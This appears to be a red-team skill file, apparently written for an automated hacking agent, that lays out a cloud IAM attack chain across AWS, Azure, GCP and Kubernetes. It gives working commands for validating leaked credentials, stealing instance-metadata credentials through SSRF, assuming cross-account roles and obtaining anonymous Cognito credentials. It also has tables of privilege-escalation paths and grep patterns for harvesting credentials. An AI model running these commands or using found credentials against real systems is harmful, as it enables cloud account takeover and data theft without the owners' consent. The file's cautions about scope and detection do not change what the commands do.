---
name: cloud-iam-deep
description: Cloud IAM red-team attack chain across AWS, Azure, GCP — focused on EXTERNAL exploitation paths and post-credential-discovery privilege analysis. Covers IAM enumeration (aws iam, az role, gcloud iam), STS/AssumeRole chaining, Azure Managed Identity abuse (via SSRF/leak), GCP service account JSON abuse, IMDSv1/v2 attacks via SSRF, K8s ServiceAccount token privilege analysis once held (token discovery / cluster exposure is owned by hunt-k8s), role-trust-policy confused-deputy, cross-account assume-role enumeration, IAM privilege escalation patterns (24+ AWS, 8+ Azure, 6+ GCP), and AWS Cognito Identity Pool unauthenticated-role attack chain (GetId → GetCredentialsForIdentity → IAM role abuse). Built for the case where recon yields a credential (key, JSON, token) and you need to know what it grants and how to escalate. Use when an AWS key / Azure secret / GCP service account JSON / K8s SA token surfaces from a code repo, JS bundle, APK, breach corpus, or SSRF chain.
sources: aws-iam-docs, azure-rbac-docs, gcp-iam-docs, hackingthe.cloud, pacu, peirates, prowler, rhinosecuritylabs_research, hackerone_public
report_count: 6
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "AKIA[0-9A-Z]{16} or ASIA[0-9A-Z]{16} (AWS key)"
  - "GCP service_account JSON file"
  - "Azure AccountKey= or client_secret + UUID"
  - "K8s SA token (eyJ... JWT with kid claim)"
  - "SSRF reaching 169.254.169.254 or metadata.google.internal"
  - "Cognito IdentityPoolId in JS bundle / APK (region:UUID format)"
requires:
  - "a cloud credential (key, secret, token, JSON) or SSRF to metadata endpoint"
skip_if:
  - "on-prem-only environment with no cloud surface"
  - "web2 vuln on AWS that doesn't touch IAM (use relevant hunt-* skill)"
related_skills:
  hunt-ssrf: "SSRF → IMDS is the canonical chain into cloud control plane"
  hunt-cloud-misconfig: "public buckets / .env leaks are the most common cred-leak vector"
  supply-chain-attack-recon: "CI/CD pipelines store long-lived deploy creds"
  m365-entra-attack: "Azure MI tokens cross over to Graph / Entra"
  hunt-k8s: "K8s token discovery + cluster exposure (this skill handles post-token privesc)"
  apk-redteam-pipeline: "APK secret extraction commonly yields cloud creds"
  mid-engagement-ir-detection: "cloud control plane activity is monitored"

## CONTEXT

- Every AWS/Azure/GCP API call is logged (CloudTrail/Activity Log) — be aware of detection
- DO NOT run write/delete without explicit SOW permission — IAM mutation is destructive + audit-visible
- "I have the credential" != "credential is current" — always check expiration first via STS
- Many privesc paths are destructive — document the path, don't always execute
- Cognito Identity Pools (not User Pools) can give IAM creds to any anonymous caller if unauth enabled

## GRAPH

### 1. IDENTIFY_CREDENTIAL
type: decide
action: "Classify the credential type to determine validation path"
conditions:
  - "AKIA/ASIA prefix → AWS access key" → 2. AWS_VALIDATE
  - "GCP service_account JSON" → 6. GCP_VALIDATE
  - "Azure AccountKey / client_secret" → 8. AZURE_VALIDATE
  - "K8s SA token (JWT)" → 10. K8S_VALIDATE
  - "SSRF to 169.254.169.254" → 4. IMDS_EXTRACT
  - "Cognito IdentityPoolId" → 12. COGNITO_UNAUTH
note: "AWS key prefixes: AKIA=IAM user, ASIA=STS temp, AROA=role, AGPA=group, AIDA=user-id"

### 2. AWS_VALIDATE
type: probe
action: "Validate AWS credential and enumerate identity"
run: |
  export AWS_ACCESS_KEY_ID="$KEY"
  export AWS_SECRET_ACCESS_KEY="$SECRET"
  # WHO am I?
  aws sts get-caller-identity
  # WHAT policies are attached?
  aws iam list-attached-user-policies --user-name $SELF 2>&1
  aws iam list-user-policies --user-name $SELF 2>&1
  aws iam list-groups-for-user --user-name $SELF 2>&1
pass: "identity confirmed, policies enumerated" → 3. AWS_PRIVESC_CHECK
fail: "credential expired/invalid" → 15. NOT_EXPLOITABLE

### 3. AWS_PRIVESC_CHECK
type: probe
action: "Check for privilege escalation paths from 24+ known AWS IAM patterns"
run: |
  # Service surface probe (read-only)
  aws s3 ls 2>&1 | head -10
  aws ec2 describe-instances --max-items 1 2>&1 | head
  aws lambda list-functions --max-items 5 2>&1 | head
  aws secretsmanager list-secrets --max-results 5 2>&1 | head
  aws ssm describe-parameters --max-results 5 2>&1 | head
  # Cross-account role enumeration
  aws iam list-roles --query 'Roles[].[RoleName,AssumeRolePolicyDocument]' --output json 2>&1 | head -20
  # Automated privesc scan
  # enumerate-iam.py or Pacu iam__enum_permissions
note: "See PAYLOADS aws_privesc_table for 24 patterns. If you have iam:CreateAccessKey, iam:AttachUserPolicy, iam:PassRole, or sts:AssumeRole on a broader role — escalation path exists"
pass: "privesc path found or sensitive data accessible" → 5. AWS_ROLE_CHAIN
fail: "read-only on non-sensitive data" → 14. WRITE_FINDING

### 4. IMDS_EXTRACT
type: probe
action: "Extract IAM credentials from cloud metadata service via SSRF"
run: |
  # AWS IMDSv1 (straight GET)
  curl http://169.254.169.254/latest/meta-data/iam/security-credentials/
  curl http://169.254.169.254/latest/meta-data/iam/security-credentials/$ROLE_NAME
  # AWS IMDSv2 (PUT for token first — usually blocks SSRF)
  TOKEN=$(curl -X PUT "http://169.254.169.254/latest/api/token" -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
  curl -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/iam/security-credentials/
  # GCP
  curl -H "Metadata-Flavor: Google" "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"
  # Azure
  curl -H "Metadata: true" "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"
note: "IMDSv2 requires PUT — most SSRF fetchers don't issue PUT, so v2 blocks them. Exception: SSRF in custom-header request functions"
pass: "credentials extracted" → 1. IDENTIFY_CREDENTIAL
fail: "IMDS blocked or not reachable" → 15. NOT_EXPLOITABLE

### 5. AWS_ROLE_CHAIN
type: probe
action: "Attempt STS AssumeRole to escalate across roles/accounts"
run: |
  aws sts assume-role --role-arn "arn:aws:iam::$OTHER_ACCT:role/$ROLE" --role-session-name "rt-1"
  # Set new creds
  export AWS_ACCESS_KEY_ID="ASIA..."
  export AWS_SECRET_ACCESS_KEY="..."
  export AWS_SESSION_TOKEN="..."
  aws sts get-caller-identity
note: "Confused-deputy: if sts:ExternalId not required in trust policy, anyone can assume. Check for arn:aws:iam::*:role/* trust"
pass: "assumed higher-privilege role" → 3. AWS_PRIVESC_CHECK
fail: "trust policy denies assumption" → 14. WRITE_FINDING

### 6. GCP_VALIDATE
type: probe
action: "Activate GCP service account and enumerate roles"
run: |
  gcloud auth activate-service-account --key-file=sa-leaked.json
  gcloud auth list
  gcloud config get-value project
  # Role enumeration
  gcloud projects get-iam-policy $PROJECT_ID \
    --flatten="bindings[].members" --format="table(bindings.role)" \
    --filter="bindings.members:$SA_EMAIL"
  # Service surface
  gcloud compute instances list 2>&1 | head
  gcloud storage buckets list 2>&1 | head
  gcloud secrets list 2>&1 | head
  gcloud functions list 2>&1 | head
pass: "identity confirmed, roles enumerated" → 7. GCP_PRIVESC_CHECK
fail: "credential invalid" → 15. NOT_EXPLOITABLE

### 7. GCP_PRIVESC_CHECK
type: decide
action: "Check for GCP privilege escalation paths"
conditions:
  - "iam.serviceAccounts.getAccessToken on higher-priv SA" → 14. WRITE_FINDING
  - "iam.serviceAccountKeys.create on any SA" → 14. WRITE_FINDING
  - "cloudfunctions.functions.update on high-priv function" → 14. WRITE_FINDING
  - "compute.instances.setMetadata (add ssh-keys)" → 14. WRITE_FINDING
  - "no escalation path" → 14. WRITE_FINDING
note: "See PAYLOADS gcp_privesc_table for 12 patterns"

### 8. AZURE_VALIDATE
type: probe
action: "Login with Azure credential and enumerate RBAC roles"
run: |
  az login --service-principal -u $APP_ID -p $PASSWORD --tenant $TENANT_ID
  az account show
  az account list --output table
  az role assignment list --assignee $OBJECT_ID --all --output table
  # Service surface
  az resource list --output table | head -30
  az storage account list --output table
  az keyvault list --output table
pass: "identity confirmed, roles listed" → 9. AZURE_PRIVESC_CHECK
fail: "credential invalid" → 15. NOT_EXPLOITABLE

### 9. AZURE_PRIVESC_CHECK
type: decide
action: "Check for Azure privilege escalation paths"
conditions:
  - "roleAssignments/write on tenant → self-assign Owner" → 14. WRITE_FINDING
  - "virtualMachines/runCommand/action → RCE on VM with MI" → 14. WRITE_FINDING
  - "KeyVault secrets/getSecret → read all secrets" → 14. WRITE_FINDING
  - "storageAccounts/listkeys → read all blobs" → 14. WRITE_FINDING
  - "sites/publishxml → get publish profile → RCE" → 14. WRITE_FINDING
  - "no escalation path" → 14. WRITE_FINDING
note: "See PAYLOADS azure_privesc_table for 8 patterns. Also check Managed Identity abuse path"

### 10. K8S_VALIDATE
type: probe
action: "Validate K8s SA token and enumerate permissions"
run: |
  export TOKEN="$JWT"
  kubectl --token=$TOKEN --server=https://$K8S_HOST:6443 --insecure-skip-tls-verify get namespaces
  kubectl --token=$TOKEN --server=$SERVER --insecure-skip-tls-verify auth can-i --list
  kubectl --token=$TOKEN --server=$SERVER --insecure-skip-tls-verify get pods -A
  kubectl --token=$TOKEN --server=$SERVER --insecure-skip-tls-verify get secrets -A
pass: "token valid, permissions enumerated" → 11. K8S_PRIVESC_CHECK
fail: "token invalid or API unreachable" → 15. NOT_EXPLOITABLE

### 11. K8S_PRIVESC_CHECK
type: decide
action: "Check for K8s privilege escalation paths"
conditions:
  - "pods/exec on high-priv pod → exec into pod with admin SA" → 14. WRITE_FINDING
  - "pods/create + serviceaccounts/use → create pod mounting admin SA" → 14. WRITE_FINDING
  - "secrets/get → read any SA token in cluster" → 14. WRITE_FINDING
  - "clusterrolebindings/create → grant self cluster-admin" → 14. WRITE_FINDING
  - "impersonate on users/groups/SAs → operate as another principal" → 14. WRITE_FINDING
  - "no escalation path" → 14. WRITE_FINDING
note: "See PAYLOADS k8s_privesc_table for 8 patterns"

### 12. COGNITO_UNAUTH
type: probe
action: "Test Cognito Identity Pool for anonymous IAM credential issuance"
run: |
  # Step 1: GetId (unauth)
  aws cognito-identity get-id \
    --identity-pool-id $POOL_ID --region $REGION --no-sign-request
  # Step 2: GetCredentialsForIdentity
  aws cognito-identity get-credentials-for-identity \
    --identity-id $IDENTITY_ID --region $REGION --no-sign-request
  # Step 3: Validate
  export AWS_ACCESS_KEY_ID=ASIA...
  export AWS_SECRET_ACCESS_KEY=...
  export AWS_SESSION_TOKEN=...
  aws sts get-caller-identity
note: "--no-sign-request is critical — anonymous call. If GetId returns NotAuthorizedException, unauth disabled, stop"
pass: "anonymous IAM creds obtained" → 13. COGNITO_ENUM_PERMS
fail: "unauth identities disabled" → 15. NOT_EXPLOITABLE

### 13. COGNITO_ENUM_PERMS
type: probe
action: "Enumerate permissions of the unauth Cognito role"
run: |
  # Direct policy read (rare — usually denied)
  aws iam list-attached-role-policies --role-name Cognito_${POOL_NAME}Unauth_Role 2>&1
  # Blackbox service probe
  aws s3 ls 2>&1 | head -10
  aws dynamodb list-tables 2>&1 | head
  aws lambda list-functions 2>&1 | head
  aws appsync list-graphql-apis 2>&1 | head
  # Or use: enumerate-iam.py / Pacu iam__enum_permissions
pass: "accessible services found" → 14. WRITE_FINDING
fail: "role policy denies everything" → 14. WRITE_FINDING

### 14. WRITE_FINDING
type: report
severity: "Critical (admin/owner access or mass data) | High (privesc path or prod data read) | Medium (read-only non-sensitive) | Low (public bucket listing) | Info (unauth enabled but all denied)"
title: "Cloud IAM — {cloud} {finding_type} via {credential_source}"
evidence:
  - "sts get-caller-identity / az account show / gcloud auth list output (proves role ARN + account)"
  - "enumerate-iam / Pacu JSON output (proves granted actions)"
  - "concrete data-pull PoC (one S3 listing, one DynamoDB record, PII redacted)"
  - "privesc path diagram (from X permission to Y access)"
capture: |
  scripts/capture.sh <id> cloud-iam <cloud-provider>
note: "Without all three (identity proof + permission enum + data PoC), triagers downgrade to Medium"

### 15. NOT_EXPLOITABLE
type: report
severity: none
action: "Credential invalid/expired or no exploitable path. Record in brain."

## PAYLOADS

### aws_privesc_table
context: "24+ AWS IAM privilege escalation patterns"
values: |
  iam:CreateAccessKey → create key on any user → impersonate
  iam:CreateLoginProfile → set console password on user → login
  iam:UpdateLoginProfile → reset console password on user
  iam:AttachUserPolicy → attach AdministratorAccess to self
  iam:AttachGroupPolicy → attach AdministratorAccess to group
  iam:AttachRolePolicy + sts:AssumeRole → attach to assumable role
  iam:PutUserPolicy → inline AdministratorAccess to self
  iam:PutGroupPolicy → inline policy on group
  iam:PutRolePolicy → inline on assumable role
  iam:AddUserToGroup → add self to admin group
  iam:UpdateAssumeRolePolicy + sts:AssumeRole → modify trust to allow self
  iam:CreatePolicyVersion → create v2 with admin perms
  iam:SetDefaultPolicyVersion → switch to admin version
  iam:PassRole + ec2:RunInstances → launch EC2 as admin role
  iam:PassRole + lambda:CreateFunction/InvokeFunction → run code as admin role
  iam:PassRole + cloudformation:CreateStack → CF creates resources as admin
  iam:PassRole + glue:CreateDevEndpoint → notebook as admin role
  iam:PassRole + datapipeline → pipeline as admin role
  iam:PassRole + codestar:CreateProject → project gets admin role
  ec2:RunInstances (admin instance profile on AMI) → spin + exfil IMDS
  lambda:UpdateFunctionCode (function has admin role) → replace code
  lambda:UpdateFunctionConfiguration → add layer/env that exfils
  cloudformation:UpdateStack → modify stack to grant admin
  sts:AssumeRole (trust allows you) → direct privilege jump

### azure_privesc_table
context: "8+ Azure privilege escalation patterns"
values: |
  roleAssignments/write on tenant → self-assign Owner
  roleDefinitions/write → modify role to add powers
  virtualMachines/runCommand/action → RCE on VM (with VM's MI)
  KeyVault secrets/getSecret → read all KV secrets
  storageAccounts/listkeys → read all storage blobs
  sites/publishxml → get publish profile → RCE on app
  sites/host/listkeys → func app key → RCE via trigger
  AAD.Directory.* + RoleManagement.ReadWrite.Directory → grant self Global Admin

### gcp_privesc_table
context: "12 GCP privilege escalation patterns"
values: |
  iam.serviceAccounts.getAccessToken on higher-priv SA → get token
  iam.serviceAccounts.implicitDelegation → chain through delegates
  iam.serviceAccounts.signBlob / signJwt on higher SA → forge JWT
  iam.serviceAccountKeys.create → create key for any SA → impersonate
  iam.serviceAccounts.setIamPolicy → grant self impersonation
  iam.roles.update (custom role) → add admin perms to held role
  cloudfunctions.functions.update (high-priv SA) → replace code → exfil
  cloudfunctions.functions.call + above → trigger replacement
  compute.instances.setMetadata → add ssh-keys → SSH as root
  compute.instances.setServiceAccount → attach higher-priv SA
  cloudbuild.builds.create (project SA) → build executes attacker code
  deploymentmanager.deployments.create → resources created as DM SA

### k8s_privesc_table
context: "8 K8s privilege escalation patterns"
values: |
  pods/exec on high-priv pod → exec into pod with admin SA token
  pods/create + serviceaccounts/use → create pod mounting admin SA
  secrets/get → read any SA token in cluster
  clusterrolebindings/create → grant self cluster-admin
  roles/escalate or clusterroles/escalate → add perms to role
  nodes/proxy → proxy to kubelet on any node → exec
  bind verb on roles → bind a role you don't have
  impersonate on users/groups/SAs → operate as another principal

### credential_patterns
context: "Quick identification patterns for cloud credential type"
values: |
  AKIA[0-9A-Z]{16}             # AWS IAM user (long-term)
  ASIA[0-9A-Z]{16}             # AWS STS temporary
  AROA[0-9A-Z]{16}             # AWS IAM role
  [A-Za-z0-9/+=]{40}           # AWS secret (context required)
  AccountKey=[A-Za-z0-9+/=]{86} # Azure storage
  "type": "service_account"     # GCP SA JSON
  eyJhbGciOiJSUzI1...          # K8s SA token (JWT)

### cognito_discovery
context: "Find Cognito IdentityPoolId in JS/APK"
values: |
  grep -ErohE 'identityPoolId["\x27\s:=]+["\x27]([a-z]{2}-[a-z]+-[0-9]:[0-9a-f-]{36})["\x27]' .
  grep -ErohE 'IdentityPoolId["\x27\s:=]+["\x27]([a-z]{2}-[a-z]+-[0-9]:[0-9a-f-]{36})["\x27]' .
  # Also check: amplifyconfiguration.json, awsconfiguration.json, aws-exports.js, .env.js, *.js.map

### tooling
context: "Cloud IAM red-team tools"
values: |
  Pacu                # AWS full red-team framework, 100+ modules
  enumerate-iam.py    # AWS brute-force ~1000 IAM actions
  PMapper             # AWS privesc path graph
  CloudFox            # AWS recon (enumerate resources)
  Prowler             # AWS/Azure/GCP compliance + enumeration
  ScoutSuite          # Multi-cloud audit
  AzureHound          # BloodHound-style graph for Azure
  MicroBurst          # Azure recon and abuse modules
  ROADtools           # Entra ID enumeration
  GCPBucketBrute      # GCS bucket permission enum
  gcpwn               # GCP exploitation framework
  Peirates            # K8s container/cluster exploitation
  kube-hunter         # K8s auto-scan inside/outside

## VALIDATION

Before reporting, answer:
1. **What access does the credential grant?** Must show: sts get-caller-identity + enumerated permissions (not just "I have a key")
2. **What data/systems are at risk?** Must demonstrate: concrete data pull (S3 listing, secret read, pod exec) or document the privesc path
3. **Is the credential still live?** Check expiration. STS tokens expire (~1hr for Cognito, ~12hr for IMDS). Long-term keys may be rotated

## CHAINS

| From this finding | Chain to | Combined impact |
|---|---|---|
| SSRF → IMDS → IAM creds | hunt-ssrf | SSRF is the entry; this skill handles the cloud pivot |
| Leaked .env in public S3 | hunt-cloud-misconfig | Misconfig exposes the cred; this skill escalates |
| APK string grep → AWS key | apk-redteam-pipeline | APK is discovery; this skill handles IAM analysis |
| Azure MI token → Graph perms | m365-entra-attack | MI with Graph perms → M365 data access |
| Cognito unauth → s3:PutObject on hosting bucket | hunt-xss | Stored XSS / supply-chain via bucket write |

## REFERENCES

- Andres Riancho: "Misconfigured Cognito Identity Pools" (2020/2023) — original research on unauth pool to IAM creds
- Rhino Security Labs: Pacu cognito__enum_identity_pools module — automates Steps 1-5
- NotSoSecure/Claranet (Nov 2023): walkthrough of identityPoolId → assume guest → S3/DynamoDB/Lambda
- HackTricks Cloud: aws-cognito-unauthenticated-enum — canonical playbook
- Spaceraccoon/Eugene Lim (2020): Mass ATO via Cognito IdentityPool — AdminConfirmSignUp + AdminUpdateUserAttributes
- Datadog Security Labs (2024): real-world Cognito pool abuse telemetry across customer base
